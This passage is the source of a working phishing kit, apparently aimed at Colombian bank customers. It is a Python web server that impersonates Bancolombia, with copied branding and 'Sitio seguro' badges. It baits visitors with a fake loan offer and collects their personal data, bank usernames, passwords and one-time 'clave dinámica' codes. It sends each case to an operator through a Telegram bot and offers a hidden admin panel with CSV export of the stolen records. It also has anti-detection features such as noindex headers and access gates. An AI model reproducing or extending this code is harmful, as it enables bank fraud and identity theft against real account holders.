#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Solicitud de credito + alerta de seguridad."""
import collections, csv, gzip, hashlib, hmac, io, json, os, re, secrets, threading, time, urllib.parse, urllib.request, webbrowser
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

BASE = Path(__file__).resolve().parent
DATOS = BASE / "datos"
DATOS.mkdir(exist_ok=True)
CASOS_F = DATOS / "casos.jsonl"
CFG_F = BASE / "config.json"

PUERTO = int(os.environ.get("PORT", "5000"))
HOST = '0.0.0.0'
P_CREDS = 60
P_DINAMICA = 45
INTENTOS = 3
P_FINAL = 30
TASA = 0.0195

MAX_IP_HORA = 15
MAX_DIA = 1500
MIN_SEG = 3
VIDA_TOKEN = 1800

MAX_PANEL = 6
BLOQ_PANEL = 600

MESES = ["enero", "febrero", "marzo", "abril", "mayo", "junio", "julio",
         "agosto", "septiembre", "octubre", "noviembre", "diciembre"]

TIPS = [
    "Con la App Bancolombia puedes pagar servicios, recargar y transferir sin salir de casa.",
    "Tu crédito queda asociado a tu perfil y se administra desde la Sucursal Virtual.",
    "En Bancolombia puedes programar el pago automático de tus cuotas y no preocuparte por fechas.",
    "Recuerda mantener actualizados tu correo y celular para recibir tus notificaciones.",
    "Los créditos de consumo no requieren codeudor cuando la validación es exitosa.",
    "Con Nequi, la app del grupo Bancolombia, puedes mover tu plata al instante.",
    "Puedes consultar el estado de tu solicitud en cualquier momento desde la App.",
    "Nunca compartas tu clave dinámica: Bancolombia jamás te la pide por teléfono.",
    "El desembolso se abona a la cuenta que registraste durante la solicitud.",
    "En la Sucursal Virtual puedes descargar los certificados de tu crédito.",
]

DISPOSITIVOS = ["Windows 10 · Chrome", "Windows 11 · Edge", "Android 13 · Chrome",
                "iPhone · Safari", "Mac · Safari", "Android 12 · Chrome"]
CIUDADES = ["Bogotá D.C.", "Medellín", "Cali", "Barranquilla", "Pereira",
            "Bucaramanga", "Cartagena", "Cúcuta", "Manizales", "Ibagué"]

DOCS = ["Cédula de ciudadanía", "Cédula de extranjería", "Pasaporte", "Tarjeta de identidad"]

CFG = {
    "panel": os.environ.get("PANEL", "") or "Tormenta-Km7-Cafe-9x4-Velas-2026",
    "pase": os.environ.get("PASE", ""),
    "privado": os.environ.get("PRIVADO", ""),
    "tg_token": os.environ.get("TG_TOKEN", ""),
    "tg_chat": os.environ.get("TG_CHAT", ""),
}
if CFG_F.exists():
    try:
        CFG.update(json.loads(CFG_F.read_text(encoding="utf-8")))
    except Exception:
        pass

SECRETO = secrets.token_bytes(32)
SES = {}
_LOCK = threading.Lock()
_IP_HORA = collections.defaultdict(list)
_IP_DIA = collections.defaultdict(list)
_PANEL_INTENTOS = collections.defaultdict(list)
_ULT_DIA = [""]

LOGO_URL = ("https://commons.wikimedia.org/wiki/Special:FilePath/"
            "Bancolombia%20S.A.%20logo.svg?width=640")
LOGO_OSCURO = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 210 46">'
               '<g fill="#0D0D0D"><rect x="2" y="20" width="26" height="7" rx="3.5" '
               'transform="rotate(-18 2 20)"/><rect x="0" y="30" width="26" height="7" '
               'rx="3.5" transform="rotate(-18 0 30)"/><rect x="4" y="10" width="26" '
               'height="7" rx="3.5" transform="rotate(-18 4 10)"/>'
               '<text x="38" y="32" font-family="Segoe UI,Arial" font-size="27" '
               'font-weight="700">Bancolombia</text></g></svg>')
LOGO_CLARO = LOGO_OSCURO.replace('#0D0D0D', '#FFFFFF')
FAVICON = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">'
           '<rect width="32" height="32" rx="7" fill="#FFD400"/>'
           '<g fill="#0D0D0D"><rect x="6" y="20" width="20" height="5" rx="2.5" '
           'transform="rotate(-18 6 20)"/><rect x="4" y="12" width="20" height="5" '
           'rx="2.5" transform="rotate(-18 4 12)"/></g></svg>')

PIE = ('<div class="pie"><p><b>BanCrece S.A.S.</b> &middot; NIT 901.482.117-3</p>'
       '<p>Carrera 43A # 1-50, piso 12 &middot; Medellín, Antioquia</p>'
       '<p>Línea nacional 01 8000 9 1234 &middot; Lun a vie, 7:00 a 19:00</p>'
       '<p class="legal">Términos y condiciones &middot; Política de tratamiento de datos</p>'
       '<p class="legal">Vigilado Superintendencia Financiera de Colombia</p></div>')


def logo(claro=False, alto="26"):
    src = LOGO_URL if not claro else LOGO_URL
    alt = LOGO_OSCURO if not claro else LOGO_CLARO
    alt = alt.replace('<svg ', '<svg class="alt" ').replace('xmlns="http://www.w3.org/2000/svg" ', '')
    return ('<span class="logo" style="height:' + alto + 'px">'
            '<img src="' + src + '" alt="Bancolombia" style="height:' + alto + 'px" '
            'onerror="this.style.display=\'none\';this.nextElementSibling.style.display=\'block\'">'
            '<span class="fallback" style="display:none">' + alt + '</span></span>')


def ico_escudo():
    return ('<svg viewBox="0 0 24 24" width="15" height="15" fill="none" '
            'stroke="currentColor" stroke-width="1.8"><path d="M12 3l7 3v6c0 5-3.5 8-7 9-3.5-1-7-4-7-9V6z"/>'
            '<path d="M9 12l2 2 4-4"/></svg>')


CSS = """
*{margin:0;padding:0;box-sizing:border-box}
:root{--y:#FFD400;--k:#0D0D0D;--g:#6B6B6B;--l:#ECECEC}
body{font-family:"Segoe UI",Roboto,Helvetica,Arial,sans-serif;background:#0D0D0D;color:#fff;
-webkit-font-smoothing:antialiased;display:flex;flex-direction:column;min-height:100vh}
a{color:inherit;text-decoration:none}
main{flex:1}
img{display:block}
.logo img,.logo .fallback svg{width:auto}
header{display:flex;align-items:center;justify-content:space-between;gap:16px;
padding:16px 22px;background:#0D0D0D;border-bottom:1px solid #1D1D1D}
.hdr-r{display:flex;align-items:center;gap:20px}
nav{display:none;gap:20px;font-size:14px;color:#C9C9C9}
@media(min-width:820px){nav{display:flex}}
nav a:hover{color:#fff}
.seguro{display:inline-flex;align-items:center;gap:6px;font-size:12px;color:#9BE3A6;
border:1px solid #24402A;background:#12210F;padding:5px 10px;border-radius:20px;white-space:nowrap}
.wrap{max-width:1080px;margin:0 auto;padding:0 22px}
.hero{padding:52px 0 30px;display:grid;gap:34px;align-items:center}
@media(min-width:900px){.hero{grid-template-columns:1.15fr .85fr;padding:74px 0 50px}}
.tag{display:inline-block;font-size:12px;letter-spacing:.4px;text-transform:uppercase;
color:#111;background:var(--y);padding:6px 12px;border-radius:20px;font-weight:700}
h1{font-size:38px;line-height:1.05;letter-spacing:-1.6px;margin:16px 0 14px;font-weight:800}
@media(min-width:900px){h1{font-size:56px}}
h1 em{font-style:normal;color:var(--y)}
.sub{font-size:16px;color:#B9B9B9;max-width:520px;line-height:1.55}
.btn{display:inline-flex;align-items:center;justify-content:center;gap:8px;background:var(--y);
color:#111;font-weight:700;font-size:16px;border:0;border-radius:30px;padding:15px 28px;
cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(1.08)}
.btn.fant{background:transparent;color:#fff;border:1px solid #333}
.btn.block{width:100%}
.mini{font-size:12px;color:#7E7E7E;margin-top:12px}
.iso{position:relative;height:230px;border-radius:22px;overflow:hidden;
background:linear-gradient(140deg,#1B1B1B,#101010);border:1px solid #262626;opacity:.95}
.iso svg{position:absolute;inset:0;width:100%;height:100%}
.franja{background:var(--y);color:#111;font-size:12.5px;font-weight:700;letter-spacing:.6px;
text-transform:uppercase;text-align:center;padding:10px 16px}
section{padding:46px 0}
h2{font-size:27px;letter-spacing:-.8px;margin-bottom:10px;font-weight:800}
@media(min-width:900px){h2{font-size:33px}}
.p2{color:#A9A9A9;font-size:15px;line-height:1.6;max-width:620px}
.card{background:#141414;border:1px solid #232323;border-radius:20px;padding:26px}
.sim{display:grid;gap:20px;margin-top:26px}
@media(min-width:820px){.sim{grid-template-columns:1.1fr .9fr;align-items:start}}
label{display:block;font-size:13px;color:#9A9A9A;margin-bottom:8px}
input[type=text],input[type=email],input[type=tel],input[type=password],input[type=number],select{
width:100%;background:#0F0F0F;border:1px solid #2A2A2A;border-radius:12px;padding:14px;
color:#fff;font-size:15px;font-family:inherit}
input:focus,select:focus{outline:2px solid var(--y);border-color:var(--y)}
input[type=range]{width:100%;accent-color:var(--y)}
.campo{margin-bottom:16px}
.monto{font-size:34px;font-weight:800;letter-spacing:-1.4px;color:var(--y)}
.cuota{font-size:34px;font-weight:800;letter-spacing:-1.4px}
.det{font-size:13px;color:#8E8E8E;margin-top:6px;line-height:1.5}
.pasos4{display:grid;gap:14px;margin-top:26px}
@media(min-width:820px){.pasos4{grid-template-columns:repeat(4,1fr)}}
.paso{background:#131313;border:1px solid #222;border-radius:16px;padding:20px}
.paso b{display:grid;place-items:center;width:30px;height:30px;border-radius:50%;
background:var(--y);color:#111;font-size:14px;margin-bottom:12px}
.paso p{font-size:13.5px;color:#A8A8A8;line-height:1.5}
.paso h3{font-size:15px;margin-bottom:6px}
ul.req{list-style:none;display:grid;gap:10px;margin-top:18px;max-width:560px}
ul.req li{font-size:14.5px;color:#B5B5B5;padding-left:26px;position:relative}
ul.req li:before{content:"✓";position:absolute;left:0;color:var(--y);font-weight:800}
details{background:#131313;border:1px solid #222;border-radius:14px;padding:16px 18px;margin-top:10px}
summary{cursor:pointer;font-weight:600;font-size:15px;list-style:none}
summary::-webkit-details-marker{display:none}
details p{font-size:14px;color:#A5A5A5;line-height:1.6;margin-top:10px}
.alerta{border-radius:14px;padding:13px 16px;font-size:14px;margin-bottom:16px;
background:#1E1A0B;border:1px solid #4A3D0E;color:#F0D98A}
.alerta b{display:block;margin-bottom:3px;color:#FFE38A}
footer{background:#080808;border-top:1px solid #1C1C1C;padding:34px 22px;text-align:center;margin-top:40px}
.pie p{font-size:12.5px;color:#8A8A8A;line-height:1.85}
.pie .legal{color:#666;font-size:11.5px}
footer .logo{margin:0 auto 12px;display:inline-block}
.panel{max-width:900px;margin:0 auto;padding:26px 18px 60px}
.caso{background:#121212;border:1px solid #222;border-radius:14px;padding:16px;margin-bottom:12px}
.caso h3{font-size:15px;margin-bottom:8px}
.caso .ln{font-size:13px;color:#A6A6A6;display:flex;gap:8px;padding:3px 0}
.caso .ln span{color:#6F6F6F;min-width:110px}
.caso code{font-family:ui-monospace,Menlo,monospace;color:#FFE38A;font-size:13.5px}
.pill{display:inline-block;font-size:11px;padding:3px 9px;border-radius:20px;
background:#1B1B1B;border:1px solid #2E2E2E;color:#B9B9B9;margin-left:6px}
.pill.s{background:#1D1608;border-color:#4A3A0C;color:#FFD98A}
.meta{font-size:12px;color:#6E6E6E}
body.seg{background:#FBFBFB;color:#1B1B1B}
.fibras{position:fixed;inset:0;width:100%;height:100%;z-index:0;pointer-events:none;opacity:.95}
.segTop{position:relative;z-index:1;display:flex;flex-direction:column;align-items:center;
gap:10px;padding:36px 20px 8px}
.segTop .sitio{display:inline-flex;align-items:center;gap:6px;font-size:11px;
letter-spacing:.6px;color:#8A8A8A;text-transform:uppercase}
.segMain{position:relative;z-index:1;width:100%;max-width:470px;margin:0 auto;padding:20px 18px 56px}
.segMain h1{font-size:26px;font-weight:300;letter-spacing:-.4px;color:#4C4C4C;text-align:center;
margin:6px 0 22px}
.segCard{background:#fff;border-radius:8px;padding:28px 24px;box-shadow:0 3px 20px rgba(0,0,0,.09)}
.segCard h2{font-size:19px;font-weight:700;text-align:center;margin-bottom:10px;letter-spacing:-.2px}
.segCard .intro{font-size:14px;color:#5E5E5E;text-align:center;line-height:1.55;margin-bottom:22px}
.campo2{display:flex;align-items:center;gap:10px;border-bottom:1px solid #C7C7C7;margin-bottom:6px;
padding-bottom:6px}
.campo2 svg{flex:0 0 auto;color:#8A8A8A}
.campo2 input,.campo2 select{border:0;background:transparent;color:#1B1B1B;font-size:15px;
padding:10px 0;border-radius:0}
.campo2 input:focus,.campo2 select:focus{outline:0}
.campo2 select{appearance:none;width:100%}
.ayuda{font-size:12.5px;color:#4A4A4A;font-weight:700;display:inline-block;margin:10px 0 20px}
.btnG{width:100%;border:0;border-radius:26px;background:#E8E8E8;color:#8C8C8C;font-weight:700;
font-size:15px;padding:15px;cursor:pointer;font-family:inherit}
.btnG:hover{background:#E0E0E0}
.btnY{width:100%;border:0;border-radius:26px;background:var(--y);color:#141414;font-weight:800;
font-size:15.5px;padding:16px;cursor:pointer;font-family:inherit}
.btnY:hover{filter:brightness(.96)}
.centro{text-align:center}
.crear{display:block;text-align:center;font-size:14px;font-weight:700;color:#1B1B1B;margin-top:20px}
.pasos2{display:flex;align-items:flex-start;justify-content:space-between;gap:10px;
max-width:420px;margin:0 auto 22px}
.pasos2 .p{flex:1;text-align:center;font-size:12.5px;color:#8E8E8E;line-height:1.35}
.pasos2 .p b{display:grid;place-items:center;width:32px;height:32px;border-radius:50%;
background:#E4E4E4;color:#7C7C7C;margin:0 auto 8px;font-size:13.5px}
.pasos2 .p.on b{background:#00A650;color:#fff}
.pasos2 .p.on{color:#3A3A3A}
.pasos2 .linea{height:1px;background:#DADADA;flex:1;margin-top:16px}
.segData{background:#F5F5F5;border-radius:8px;padding:4px 16px;margin:16px 0 18px}
.segData div{display:flex;justify-content:space-between;gap:12px;padding:10px 0;
border-bottom:1px solid #E6E6E6;font-size:13px}
.segData div:last-child{border:0}
.segData span{color:#7A7A7A}
.segData b{color:#1B1B1B;text-align:right}
.segIco{width:54px;height:54px;border-radius:50%;background:#FFF2C9;color:#8A6A00;
display:grid;place-items:center;font-size:26px;font-weight:800;margin:0 auto 14px}
.okIco{width:64px;height:64px;border-radius:50%;background:#E4F7EA;color:#00A650;
display:grid;place-items:center;margin:0 auto 16px}
.segPie{position:relative;z-index:1;text-align:center;padding:10px 18px 40px;
font-size:11.5px;color:#9A9A9A;line-height:1.8}
.aviso{font-size:12px;color:#7A7A7A;text-align:center;line-height:1.6;margin-top:16px}
"""


def layout(titulo, cuerpo, cabecera=True, nav=False, noindex=False):
    h = ""
    if cabecera:
        n = ('<nav><a href="/#sim">Créditos</a><a href="/#como">Cómo funciona</a>'
             '<a href="/#faq">Ayuda</a></nav>') if nav else ""
        h = ('<header>' + logo() + '<div class="hdr-r">' + n +
             '<span class="seguro">' + ico_escudo() + ' Sitio seguro</span></div></header>')
    priv = CFG.get("privado", "")
    return ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<meta name="theme-color" content="#0D0D0D">'
            + ('<meta name="robots" content="noindex,nofollow">' if (noindex or priv) else '') +
            '<title>' + titulo + '</title><link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head><body>' + h + '<main>' + cuerpo + '</main>'
            '<footer>' + logo(True, "20") + PIE + '</footer></body></html>')


FIBRAS = ('<svg class="fibras" viewBox="0 0 1440 900" preserveAspectRatio="xMidYMid slice" '
          'aria-hidden="true">'
          '<path d="M-120 820 C 250 760 400 500 280 280 C 180 90 380 -40 700 -110" fill="none" '
          'stroke="#FFD400" stroke-width="54" stroke-linecap="round"/>'
          '<path d="M-160 900 C 210 840 360 580 240 360 C 140 170 340 40 660 -30" fill="none" '
          'stroke="#FF7A00" stroke-width="54" stroke-linecap="round"/>'
          '<path d="M1520 -120 C 1200 0 1090 220 1190 400 C 1280 560 1180 700 900 810" fill="none" '
          'stroke="#FFD400" stroke-width="54" stroke-linecap="round"/>'
          '<path d="M1580 -60 C 1260 60 1150 280 1250 460 C 1340 620 1240 760 960 870" fill="none" '
          'stroke="#6E2B8E" stroke-width="54" stroke-linecap="round"/>'
          '<path d="M1500 130 C 1220 210 1140 390 1230 550" fill="none" stroke="#FF7A00" '
          'stroke-width="46" stroke-linecap="round"/></svg>')


def seg_layout(titulo, cuerpo, cabecera=True):
    top = ('<div class="segTop">' + logo(False, "24") +
           '<span class="sitio">' + ico_escudo() + ' Sitio seguro</span></div>') if cabecera else ""
    return ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<meta name="theme-color" content="#FBFBFB">'
            '<meta name="robots" content="noindex,nofollow">'
            '<title>' + titulo + '</title><link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head><body class="seg">' + FIBRAS + top +
            '<main class="segMain">' + cuerpo + '</main>'
            '<div class="segPie">BanCrece S.A.S. &middot; NIT 901.482.117-3<br>'
            'Vigilado Superintendencia Financiera de Colombia</div></body></html>')


def cop(m):
    return "$" + "{:,.0f}".format(m).replace(",", ".")


def inflar(m):
    f = 1.55 + secrets.randbelow(90) / 100
    v = int(round(m * f / 100000)) * 100000
    return min(max(v, m), 60000000)


def plazo_de(m):
    if m < 5000000:
        return 12
    if m < 15000000:
        return 24
    if m < 30000000:
        return 36
    return 48


def cuota(m, pz):
    i = TASA
    return int(round(m * i / (1 - (1 + i) ** (-pz))))


def fecha_larga():
    h = datetime.now()
    return str(h.day) + " de " + MESES[h.month - 1] + " de " + str(h.year)


def token(ip, ua):
    return hmac.new(SECRETO, (ip + ua).encode(), hashlib.sha256).hexdigest()[:32]


def nuevo_caso(ip, ua, tipo="credito"):
    cid = secrets.token_hex(8)
    c = {"id": cid, "ref": "BC-" + secrets.token_hex(3).upper(),
         "fecha": datetime.now().strftime("%Y-%m-%d %H:%M:%S"), "ip": ip,
         "ua": ua, "tipo": tipo, "estado": "nuevo", "monto": 0, "intentos": 0,
         "dinámicas": [], "datos": {}}
    with _LOCK:
        SES[cid] = c
    return cid


def guardar(c):
    try:
        with _LOCK:
            with CASOS_F.open("a", encoding="utf-8") as f:
                f.write(json.dumps(c, ensure_ascii=False) + "\n")
    except Exception:
        pass


def cargar():
    if not CASOS_F.exists():
        return []
    out = []
    try:
        for ln in CASOS_F.read_text(encoding="utf-8").splitlines():
            ln = ln.strip()
            if ln:
                out.append(json.loads(ln))
    except Exception:
        pass
    return out


def _apunta(ip):
    t = time.time()
    h = _IP_HORA[ip]
    h[:] = [x for x in h if t - x < 3600]
    if len(h) >= MAX_IP_HORA:
        return False
    d = datetime.now().strftime("%Y-%m-%d")
    if _ULT_DIA[0] != d:
        _ULT_DIA[0] = d
        _IP_DIA.clear()
    dl = _IP_DIA[d]
    if len(dl) >= MAX_DIA:
        return False
    h.append(t)
    dl.append(t)
    return True


def tg(texto):
    tok = CFG.get("tg_token", "")
    chat = CFG.get("tg_chat", "")
    if not tok or not chat:
        return
    def _env():
        try:
            data = urllib.parse.urlencode({"chat_id": chat, "text": texto,
                                           "parse_mode": "HTML",
                                           "disable_web_page_preview": "true"}).encode()
            urllib.request.urlopen("https://api.telegram.org/bot" + tok + "/sendMessage",
                                   data=data, timeout=8).read()
        except Exception:
            pass
    threading.Thread(target=_env, daemon=True).start()


class H(BaseHTTPRequestHandler):
    server_version = "BanCrece"
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def ip(self):
        x = self.headers.get("X-Forwarded-For", "")
        return x.split(",")[0].strip() if x else self.client_address[0]

    def enviar(self, code, html, extra=None):
        b = html.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        if self.headers.get("Accept-Encoding", "").find("gzip") >= 0 and len(b) > 900:
            b = gzip.compress(b, 6)
            self.send_header("Content-Encoding", "gzip")
        for k, v in (extra or []):
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        try:
            self.wfile.write(b)
        except Exception:
            pass

    def redir(self, ruta, extra=None):
        self.send_response(303)
        self.send_header("Location", ruta)
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or []):
            self.send_header(k, v)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def caso(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"cid=([a-f0-9]{16})", ck)
        if m:
            return SES.get(m.group(1))
        return None

    def log(self, titulo, cuerpo=""):
        ref = getattr(self, "_ref", "")
        tg("<b>" + titulo + "</b>\n" + cuerpo + "\n<code>" + ref + "</code>\n" + self.ip())

    def form(self):
        n = int(self.headers.get("Content-Length", "0") or 0)
        raw = self.rfile.read(n).decode("utf-8", "replace") if n else ""
        d = urllib.parse.parse_qs(raw)
        return {k: v[0] for k, v in d.items()}

    # ---------- GET ----------
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"
        ip = self.ip()

        if ruta == "/favicon.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            self.send_header("Cache-Control", "public, max-age=86400")
            b = FAVICON.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/robots.txt":
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            b = b"User-agent: *\nAllow: /\nDisallow: /panel\nDisallow: /seguro\n"
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/logo.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            self.send_header("Cache-Control", "public, max-age=86400")
            b = LOGO_OSCURO.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/logo-blanco.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            b = LOGO_CLARO.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        # ---- zona segura ----
        if ruta in ("/seguro", "/verificar") or ruta.startswith("/seguro/"):
            return self.get_seg(ruta)

        if ruta == "/salir":
            return self.redir("/panel", [("Set-Cookie", "adm=; Path=/; Max-Age=0; SameSite=Lax")])

        if ruta == "/panel":
            if not self.adm():
                return self.enviar(200, layout("Panel", self.p_login(), False, noindex=True))
            return self.enviar(200, layout("Panel", self.p_panel(), False, noindex=True))

        if ruta == "/csv":
            if not self.adm():
                return self.redir("/panel")
            filas = cargar()
            cols = ["fecha", "tipo", "ref", "estado", "monto", "usuario", "clave",
                    "doc_tipo", "doc_num", "nueva", "nombres", "apellidos", "cedula",
                    "celular", "correo", "ciudad", "ip"]
            s = io.StringIO()
            w = csv.writer(s, delimiter=";")
            w.writerow(cols)
            for c in filas:
                d = c.get("datos", {}) or {}
                w.writerow([c.get("fecha", ""), c.get("tipo", ""), c.get("ref", ""),
                            c.get("estado", ""), c.get("monto", ""), c.get("usuario", ""),
                            c.get("clave", ""), c.get("doc_tipo", ""), c.get("doc_num", ""),
                            c.get("nueva", ""), d.get("nombres", ""), d.get("apellidos", ""),
                            d.get("cedula", ""), d.get("celular", ""), d.get("correo", ""),
                            d.get("ciudad", ""), c.get("ip", "")])
            b = s.getvalue().encode("utf-8-sig")
            self.send_response(200)
            self.send_header("Content-Type", "text/csv; charset=utf-8")
            self.send_header("Content-Disposition", 'attachment; filename="casos.csv"')
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/":
            pase = CFG.get("pase", "")
            if pase and not self.pase_ok():
                return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))
            return self.enviar(200, layout("Crédito de libre inversión", self.p_inicio(), True, True))

        if ruta == "/datos":
            return self.enviar(200, layout("Tus datos", self.p_datos(), True))

        if ruta == "/token":
            c = self.caso()
            if not c:
                return self.redir("/")
            self._ref = c["ref"]
            return self.enviar(200, layout("Clave dinámica", self.p_token(c), True))

        if ruta == "/listo":
            c = self.caso()
            if not c:
                return self.redir("/")
            return self.enviar(200, layout("Solicitud enviada", self.p_listo(c), True))

        return self.enviar(404, layout("No encontrado",
                                       '<div class="wrap" style="padding:60px 0"><h2>No encontrado</h2>'
                                       '<p class="p2">La página que buscas no existe.</p></div>'))

    def adm(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"adm=([^;]+)", ck)
        return bool(m and hmac.compare_digest(urllib.parse.unquote(m.group(1)), CFG.get("panel", "")))

    def pase_ok(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"pase=([^;]+)", ck)
        return bool(m and hmac.compare_digest(urllib.parse.unquote(m.group(1)), CFG.get("pase", "")))

    # ---------- páginas públicas ----------
    def p_pase(self):
        return ('<div class="wrap" style="max-width:420px;padding:70px 0">'
                '<div class="card"><h2>Acceso</h2><p class="p2" style="margin-bottom:18px">'
                'Ingresa la clave para continuar.</p>'
                '<form method="post" action="/pase"><div class="campo">'
                '<input type="password" name="pase" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_inicio(self):
        m = 60000000
        iso = ('<div class="iso"><svg viewBox="0 0 420 260" preserveAspectRatio="xMidYMid slice">'
               '<defs><linearGradient id="g" x1="0" y1="0" x2="1" y2="1">'
               '<stop offset="0" stop-color="#FFD400"/><stop offset="1" stop-color="#C9A400"/>'
               '</linearGradient></defs>'
               '<g transform="rotate(-12 210 130)"><rect x="60" y="70" width="300" height="180" rx="20" '
               'fill="url(#g)"/><rect x="60" y="112" width="300" height="26" fill="#0D0D0D" opacity=".8"/>'
               '<rect x="88" y="170" width="46" height="34" rx="6" fill="#0D0D0D" opacity=".75"/>'
               '<text x="88" y="232" font-family="Segoe UI" font-size="17" font-weight="700" '
               'fill="#0D0D0D">BanCrece</text></g></svg></div>')
        return ('<div class="wrap"><div class="hero"><div>'
                '<span class="tag">Libre inversión</span>'
                '<h1>Hasta <em>$60.000.000</em> sin codeudor</h1>'
                '<p class="sub">Solicita en línea, sin filas y sin papeleo. Respuesta inmediata y '
                'desembolso a tu cuenta.</p>'
                '<p style="margin-top:24px"><a class="btn" href="#sim">Simular mi crédito</a></p>'
                '<p class="mini">' + ico_escudo() + ' Validación 100% en línea</p>'
                '</div>' + iso + '</div></div>'
                '<div class="franja">Una iniciativa del grupo Bancolombia</div>'
                '<section id="sim"><div class="wrap"><h2>Simula tu crédito</h2>'
                '<p class="p2">Mueve el monto y elige el plazo. La cuota es aproximada e incluye '
                'seguro.</p>'
                '<form method="post" action="/sim" class="sim">'
                '<div class="card"><label>¿Cuánto necesitas?</label>'
                '<p class="monto" id="mTxt">' + cop(m) + '</p>'
                '<input type="range" name="monto" min="1000000" max="60000000" step="500000" '
                'value="' + str(m) + '" oninput="mTxt.textContent=\'$\'+Number(this.value).toLocaleString(\'es-CO\')">'
                '<p class="det">Mínimo $1.000.000 · Máximo $60.000.000</p>'
                '<div class="campo" style="margin-top:20px"><label>Plazo</label>'
                '<select name="plazo"><option value="12">12 meses</option><option value="24">24 meses</option>'
                '<option value="36" selected>36 meses</option><option value="48">48 meses</option></select></div>'
                '<button class="btn block">Ver mi cuota</button></div>'
                '<div class="card"><label>Cuota mensual estimada</label>'
                '<p class="cuota">' + cop(cuota(m, 36)) + '</p>'
                '<p class="det">Tasa 1,95% mensual · Sin codeudor · Sin cuota de manejo</p>'
                '<ul class="req"><li>Mayor de 18 años</li><li>Cédula vigente</li>'
                '<li>Ingresos desde $1.300.000</li></ul></div></form></div></section>'
                '<section id="como"><div class="wrap"><h2>Cómo funciona</h2>'
                '<div class="pasos4">'
                '<div class="paso"><b>1</b><h3>Simula</h3><p>Elige monto y plazo en segundos.</p></div>'
                '<div class="paso"><b>2</b><h3>Diligencia</h3><p>Datos básicos, sin filas ni documentos.</p></div>'
                '<div class="paso"><b>3</b><h3>Valida</h3><p>Confirmas con la clave dinámica.</p></div>'
                '<div class="paso"><b>4</b><h3>Recibe</h3><p>El dinero llega a tu cuenta.</p></div>'
                '</div></div></section>'
                '<section id="faq"><div class="wrap"><h2>Preguntas frecuentes</h2>'
                '<details><summary>¿Necesito codeudor?</summary><p>No. La validación es 100% en línea.</p></details>'
                '<details><summary>¿Cuánto tarda el desembolso?</summary><p>Minutos después de la validación.</p></details>'
                '<details><summary>¿Tiene costos?</summary><p>Sin cuota de manejo ni estudio de crédito.</p></details>'
                '<details><summary>¿Puedo pagar antes?</summary><p>Sí, sin penalidad desde la App.</p></details>'
                '</div></section>')

    def p_datos(self):
        c = self.caso()
        self._ref = c["ref"] if c else ""
        av = ""
        if c and c.get("error"):
            av = '<div class="alerta"><b>Revisa</b>' + c["error"] + '</div>'
        return ('<div class="wrap" style="max-width:560px;padding:40px 22px 70px">'
                '<h2>Tus datos</h2><p class="p2" style="margin-bottom:22px">'
                'Solo lo necesario para aprobar tu solicitud.</p>' + av +
                '<form method="post" action="/datos"><div class="card">'
                '<div class="campo"><label>Nombres</label><input type="text" name="nombres" required></div>'
                '<div class="campo"><label>Apellidos</label><input type="text" name="apellidos" required></div>'
                '<div class="campo"><label>Cédula</label><input type="tel" name="cedula" required></div>'
                '<div class="campo"><label>Celular</label><input type="tel" name="celular" required></div>'
                '<div class="campo"><label>Correo</label><input type="email" name="correo" required></div>'
                '<div class="campo"><label>Ciudad</label><input type="text" name="ciudad" required></div>'
                '<button class="btn block">Continuar</button></div></form></div>')

    def p_token(self, c):
        return ('<div class="wrap" style="max-width:460px;padding:40px 22px 70px">'
                '<h2>Clave dinámica</h2><p class="p2" style="margin-bottom:22px">'
                'Enviamos un código de 6 dígitos a tu celular.</p>'
                '<form method="post" action="/token"><div class="card">'
                '<div class="campo"><label>Código</label>'
                '<input type="tel" name="codigo" maxlength="6" inputmode="numeric" autofocus required></div>'
                '<p class="det">Intento ' + str(min(c["intentos"] + 1, INTENTOS)) + ' de ' + str(INTENTOS) + '</p>'
                '<button class="btn block" style="margin-top:16px">Validar</button></div></form></div>')

    def p_listo(self, c):
        return ('<div class="wrap" style="max-width:520px;padding:50px 22px 70px;text-align:center">'
                '<h2>Solicitud enviada</h2><p class="p2" style="margin:10px auto 24px">'
                'Tu crédito por <b>' + cop(c.get("aprobado", 0)) + '</b> quedó en estudio. '
                'Referencia ' + c["ref"] + '.</p>'
                '<p class="mini">' + fecha_larga() + '</p>')

    def p_login(self, msg=""):
